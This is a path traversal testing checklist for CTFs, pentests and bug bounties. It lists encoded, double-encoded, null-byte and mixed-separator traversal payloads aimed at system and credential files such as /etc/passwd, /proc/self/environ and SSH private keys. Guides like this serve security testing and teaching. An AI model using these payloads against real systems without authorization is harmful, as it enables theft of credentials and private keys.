# Path Traversal Testing Checklist

This checklist provides a practical sequence of tests to identify path traversal vulnerabilities during CTFs, penetration tests, or bug bounty engagements. It is designed to help testers move from basic checks to more advanced bypass techniques in a structured, repeatable manner.

---

## 1. Identify User-Controlled File Path Inputs

Before testing, locate any input that influences file access:

- `filename=`  
- `path=`  
- `file=`  
- `image=`  
- `template=`  
- `document=`  
- Any URL that loads files: `/load`, `/view`, `/download`, `/image`, `/content`, `/report`

Confirm user input is reflected in filesystem-related behavior.

---

## 2. Start With Basic Traversal Payloads

Test classic directory traversal sequences:

- `../`  
- `../../`  
- `../../../etc/passwd`  
- On Windows: `..\..\..\windows\win.ini`

Observe whether:

- file content changes  
- the server errors differently  
- response times change  

Any deviation may indicate traversal handling.

---

## 3. Try URL-Encoded Traversal

If basic traversal fails, test encoded versions:

- `%2e%2e%2f`  
- `%2e%2e/`  
- `..%2f`  
- `%2e%2e%5c` (Windows)  
- Double-encoded: `%252e%252e%252f`

Look for decoding behavior differences.

---

## 4. Test Encoded Slash Variants

Check if server decodes slashes:

- `%2f` ( `/` )  
- `%5c` ( `\` )  
- Double-encoded slash: `%252f`

A successful decode may reveal traversal opportunities.

---

## 5. Attempt Absolute Path Bypass

Test whether the server accepts an absolute path directly:

- `/etc/passwd`  
- `/proc/self/environ`  
- `/var/log/auth.log`  
- `C:\Windows\win.ini`

If allowed, prefix validation may be weak.

---

## 6. Check for Non-Recursive Filtering Bypasses

Some servers strip `../` only once. Test nested or padded sequences:

- `....//`  
- `..../..\/`  
- `..%2e%2e/`  
- `....\\../`

Watch for filters exposing traversal after stripping.

---

## 7. Test Null Byte Bypass

If the server requires a safe extension (e.g., `.png`), try:

- `/etc/passwd%00.png`  
- `/etc/hosts%00.jpg`

Look for mismatch between validation and filesystem interpretation.

---

## 8. Try Double-Decoding Payloads

If encoded payloads are sanitized, use double-encoded variants:

- `%252e%252e%252fetc%252fpasswd`  
- `..%252f..%252fsecret.txt`

Check whether deeper layers decode again and reintroduce traversal.

---

## 9. Test Mixed Slash Payloads

Servers handling mixed OS conventions may accept:

- `..\../`  
- `../..\\`  
- `..\\..\\`

Useful when the app filters only one slash variant.

---

## 10. Validate Behavior of Start-of-Path Restrictions

If the app forces a required prefix (e.g., `/static/`), try injecting traversal after it:

- `/static/../../../../etc/passwd`  
- `/images/../config.yaml`

Check if the final resolved path escapes the expected directory.

---

## 11. Look for Overlong or Chunked Traversal

Sometimes extremely long or repeated sequences bypass filters:

- 50+ repetitions of `../`  
- Deeply nested encoded segments  
- Mixed encoded + literal traversal chains

Useful for poorly implemented sanitizers.

---

## 12. Identify File Inclusion Routes With Weak Extension Filtering

Even when the server enforces extensions, test:

- alternate extensions: `.txt`, `.log`, `.cfg`  
- tricking extension validation using extra suffixes: `passwd.jpg`  
- bypass via merged paths: `../etc/passwd/.png`

Test whether the server uses only suffix-based filtering.

---

## 13. Attempt OS-Specific Payload Variants

Test platform-specific traversal behaviors:

**Linux/Unix**
- `/etc/passwd`
- `/proc/self/environ`
- `/home/*/.ssh/id_rsa`

**Windows**
- `C:\Windows\win.ini`
- `C:\Users\Public\Documents\`

This reveals which filesystem conventions the backend follows.

---

## 14. Test Symlink Behavior (If Writable Paths Exist)

If the application allows file uploads or temporary file creation:

- Upload a symlink pointing to a sensitive file
- Check whether the server resolves it normally

Note: Only applicable when write access exists.

---

## 15. Observe Error Messages and Response Differences

Track:

- Absolute vs relative path errors  
- Encoding-related errors  
- Differences between 404/403/500  
- Partial file reads  
- Truncated content  

Error patterns often reveal inconsistencies in how the server processes paths.

---

## 16. Use Fuzzing for Uncommon Encodings

If everything fails, fuzz with:

- Rare Unicode dot/slash characters  
- Overlong UTF-8 encodings  
- Mixed encoding layers  
- Obscure path separators (e.g., `%c0%af`)  

Some servers accept unexpected variants.

---

## Summary Checklist (Quick Mode)

- [ ] Test raw `../` traversal  
- [ ] Test encoded traversal  
- [ ] Test encoded slashes  
- [ ] Test absolute paths  
- [ ] Test nested traversal padding  
- [ ] Test null byte extension bypass  
- [ ] Test double-decoding  
- [ ] Test mixed OS separators  
- [ ] Test prefix-based validation flaws  
- [ ] Test long/oversized traversal chains  
- [ ] Test extension enforcement bypasses  
- [ ] Test OS-specific payloads  
- [ ] Check symlink behavior (if write access)  
- [ ] Analyze error responses  
- [ ] Fuzz uncommon encodings  

This checklist provides a complete path traversal testing workflow for real-world pentests, CTFs, and bug bounty work.

